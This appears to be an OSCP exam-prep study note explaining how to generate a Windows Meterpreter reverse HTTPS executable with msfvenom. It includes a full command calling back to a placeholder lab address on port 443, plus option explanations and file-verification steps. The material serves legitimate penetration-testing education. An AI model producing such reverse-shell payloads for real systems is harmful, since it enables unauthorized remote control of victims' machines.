---
title: "Metasploit Framework — Generate a Windows PE Payload"
clip: pwk-126
tags:
  - oscp/pwk-video
  - oscp/binary-payloads
---
# Metasploit Framework — Generate a Windows PE Payload

[← Metasploit: Payload Transports and Callback Behavior](125%20-%20Metasploit%20Framework%20%E2%80%94%20Payload%20Transports%20and%20Callback%20Behavior.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Metasploit: Configure the Multi-Handler →](127%20-%20Metasploit%20Framework%20%E2%80%94%20Configure%20the%20Multi-Handler.md)

**Search tags:** #oscp/clip/pwk-126 #oscp/bok/metasploit-framework #oscp/binary-payloads

## Contents

- [Summary](#summary)
- [Interpretation](#interpretation)
- [Exam workflow](#exam-workflow)
- [Commands](#commands)
- [References](#references)

## Summary

- `msfvenom -l payloads` lists payloads; the clip generates `windows/meterpreter/reverse_https` as a Windows PE executable for 32-bit x86, with callback port 443.
- `LHOST` must be reachable from the lab target; `LPORT` is the callback port. `-f exe`, `--platform windows`, and `-a x86` define output format and architecture; `-o` writes the file.
- The generated executable contains the callback configuration and must match the listener payload/address/port. File creation or transfer does not prove execution or a session.
- The current guide permits `msfvenom` within its stated rules; Meterpreter use remains limited to one chosen target. Keep this reverse payload example in an isolated lab unless current exam rules explicitly allow it.

## Interpretation

- Use `file` and a hash to record artifact format/integrity. Ensure x86 matches the target and the callback route reaches the listener.
- HTTPS transport may still be blocked or inspected; the payload name does not establish successful egress or bypass.

## Exam workflow

1. In a controlled lab, confirm target OS/architecture and identify an authorized callback interface reachable from the target.
2. Select a payload compatible with the exploit/handler; set callback address and port to the planned listener.
3. Generate only the required format, platform, and architecture. Verify the file type and hash before transfer.
4. Start a matching handler before running the artifact; verify a session arrives and identify the host/account.
5. Keep Meterpreter execution within the current guide's one-target limit and document settings used.

## Commands
**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Controlled-lab example.** `msfvenom` is allowed under the current guide's stated limits; this Meterpreter payload is for one chosen target only.

```bash
msfvenom -p windows/meterpreter/reverse_https LHOST=192.0.2.10 LPORT=443 -f exe --platform windows -a x86 -o /tmp/reverse_meterpreter_https.exe
file /tmp/reverse_meterpreter_https.exe
sha256sum /tmp/reverse_meterpreter_https.exe
```

`192.0.2.10` is a documentation address; substitute a callback IP on the isolated lab network. `-p` selects the payload; `LHOST`/`LPORT` set callback; `-f exe`, `--platform windows`, and `-a x86` set output/platform/architecture; `-o` writes the file. The file type and hash do not prove a session.


## References

- [Current OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)

[← Metasploit: Payload Transports and Callback Behavior](125%20-%20Metasploit%20Framework%20%E2%80%94%20Payload%20Transports%20and%20Callback%20Behavior.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Metasploit: Configure the Multi-Handler →](127%20-%20Metasploit%20Framework%20%E2%80%94%20Configure%20the%20Multi-Handler.md)
